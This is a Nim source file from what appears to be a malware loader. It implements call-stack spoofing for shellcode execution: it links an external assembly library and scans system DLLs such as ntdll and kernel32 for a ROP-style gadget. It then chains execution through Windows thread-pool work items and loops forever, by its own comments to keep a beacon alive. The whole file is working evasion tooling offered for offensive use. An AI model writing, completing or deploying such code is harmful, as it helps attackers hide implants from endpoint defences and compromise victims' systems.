#═══════════════════════════════════════════════════════════════
# CALLSTACK SPOOFING - FFI to Original Assembly
#═══════════════════════════════════════════════════════════════
# Links against the original compiled Callback.asm from ThreadPoolExecChain
# This guarantees the x64 assembly works correctly
#═══════════════════════════════════════════════════════════════

when USE_TAIL_CALL_CHAIN:
  import winim/lean
  when defined(VERBOSE):
    import strformat

  # Link against the compiled assembly library
  {.passL: "C:\\Users\\admin\\Desktop\\home\\claude_loader\\libraries\\libcallback.lib".}

  # External symbols from Callback.asm
  var GCONTEXT* {.importc: "GCONTEXT".}: pointer
  var GINDEX* {.importc: "GINDEX".}: uint64
  var GCCTX* {.importc: "GCCTX".}: pointer
  var GLOCK* {.importc: "GLOCK".}: uint64

  # External callbacks from Callback.asm (raw procedure symbols)
  proc FirstCallback_impl {.importc: "FirstCallback".}
  proc GenericCallback_impl {.importc: "GenericCallback".}
  proc LastCallback_impl {.importc: "LastCallback".}

  # Helper procs to get callback addresses
  proc FirstCallback*(): pointer {.inline.} =
    cast[pointer](FirstCallback_impl)

  proc GenericCallback*(): pointer {.inline.} =
    cast[pointer](GenericCallback_impl)

  proc LastCallback*(): pointer {.inline.} =
    cast[pointer](LastCallback_impl)

  # WorkItemContext structure (56 bytes, must match C++ definition)
  type
    PWorkItemContext* = ptr WorkItemContext
    WorkItemContext* {.packed.} = object
      fun*: pointer           # 8 bytes - Function pointer
      retAddress*: pointer    # 8 bytes - Return address
      argc*: uint64           # 8 bytes - Argument count (0-4)
      args*: array[4, pointer] # 32 bytes - Arguments

  const WORK_ITEM_SIZE* = 56  # sizeof(WorkItemContext)

  # MODULEINFO structure for K32GetModuleInformation
  type
    MODULEINFO* {.pure.} = object
      lpBaseOfDll*: pointer
      SizeOfImage*: DWORD
      EntryPoint*: pointer

  # Windows API for module information
  proc K32GetModuleInformation*(hProcess: HANDLE, hModule: HMODULE,
                                lpmodinfo: ptr MODULEINFO, cb: DWORD): WINBOOL
                                {.stdcall, dynlib: "kernel32", importc: "K32GetModuleInformation".}

  #═══════════════════════════════════════════════════════════════
  # PATTERN SEARCH - Gadget Discovery
  #═══════════════════════════════════════════════════════════════

  proc findGadgetMultiDll*(): pointer =
    ## Searches multiple DLLs for the MOV [RBX], RAX gadget pattern
    ## Returns gadget address or nil if not found

    # Gadget pattern: MOV [RBX], RAX
    # E8 ?? ?? ?? ?? 48 89 03 B8 01 00 00 00 EB 06 48 89 02 48 89 03 48 83 C4 20 5B C3
    let pattern = [0xE8'u8, 0x00, 0x00, 0x00, 0x00, 0x48, 0x89, 0x03, 0xB8, 0x01, 0x00, 0x00, 0x00, 0xEB, 0x06, 0x48, 0x89, 0x02, 0x48, 0x89, 0x03, 0x48, 0x83, 0xC4, 0x20, 0x5B, 0xC3]
    let mask = "x????xxxxxxxxxxxxxxxxxxxxxx"  # x = match, ? = wildcard

    let dlls = ["wininet.dll", "kernel32.dll", "ntdll.dll", "user32.dll", "advapi32.dll", "ws2_32.dll"]

    for dllName in dlls:
      when defined(VERBOSE):
        echo &"    [*] Checking {dllName}..."

      let hModule = GetModuleHandleA(dllName)
      if hModule == 0:
        continue

      # Get module info
      var modInfo: MODULEINFO
      if K32GetModuleInformation(GetCurrentProcess(), hModule, addr modInfo, cast[DWORD](sizeof(MODULEINFO))) == 0:
        continue

      let baseAddr = cast[ptr UncheckedArray[byte]](modInfo.lpBaseOfDll)
      let moduleSize = modInfo.SizeOfImage

      # Scan for pattern
      var i = 0
      while i < cast[int](moduleSize) - pattern.len:
        var found = true
        for j in 0..<pattern.len:
          if mask[j] == 'x' and baseAddr[i + j] != pattern[j]:
            found = false
            break

        if found:
          let gadgetAddr = cast[pointer](cast[uint64](baseAddr) + cast[uint64](i) + 5)  # +5 offset after CALL
          when defined(VERBOSE):
            echo &"        [+] Gadget found at 0x{cast[int](gadgetAddr):X}"
          return gadgetAddr

        i += 1

    when defined(VERBOSE):
      echo "    [!] Gadget not found in any DLL"
    return nil

  #═══════════════════════════════════════════════════════════════
  # WORK ITEM MANAGEMENT
  #═══════════════════════════════════════════════════════════════

  proc allocWorkItems*(count: int): PWorkItemContext =
    ## Allocates memory for work items
    let size = count * WORK_ITEM_SIZE
    let mem = VirtualAlloc(nil, cast[SIZE_T](size), MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
    if mem == nil:
      return nil

    # Zero out memory
    zeroMem(mem, size)

    when defined(VERBOSE):
      echo &"[*] Allocated {count} work items ({size} bytes) at 0x{cast[int](mem):X}"

    return cast[PWorkItemContext](mem)

  proc freeWorkItems*(workItems: PWorkItemContext) =
    ## Frees work items memory
    if workItems != nil:
      discard VirtualFree(workItems, 0, MEM_RELEASE)

  #═══════════════════════════════════════════════════════════════
  # CHAIN EXECUTION
  #═══════════════════════════════════════════════════════════════

  proc executeChain*(workItems: PWorkItemContext, chainDepth: int,
                     firstCallback: PTP_WORK_CALLBACK): bool =
    ## Executes a tail-call chain via thread pool using original assembly
    ## Returns true on success, false on failure

    # Initialize global context (these are the external symbols from ASM)
    GCONTEXT = workItems
    GINDEX = 0
    GLOCK = 0

    when defined(VERBOSE):
      echo &"[*] Initialized globals: GCONTEXT=0x{cast[int](GCONTEXT):X}, GINDEX={GINDEX}, GLOCK={GLOCK}"

    # Create thread pool work
    let work = CreateThreadpoolWork(firstCallback, workItems, nil)
    if work == nil:
      when defined(VERBOSE):
        echo &"[!] CreateThreadpoolWork failed: {GetLastError()}"
      return false

    when defined(VERBOSE):
      echo &"[*] Submitting thread pool work..."

    # Submit work
    SubmitThreadpoolWork(work)

    when defined(VERBOSE):
      echo "[*] Chain submitted - shellcode executing in worker thread"
      echo "[*] Waiting 5 seconds for execution..."

    Sleep(5000)  # Give it time to execute

    when defined(VERBOSE):
      echo "[+] Execution complete"
      echo "[*] Entering infinite loop to keep beacon alive..."

    # Keep process alive for beacons
    while true:
      Sleep(10000)

    return true
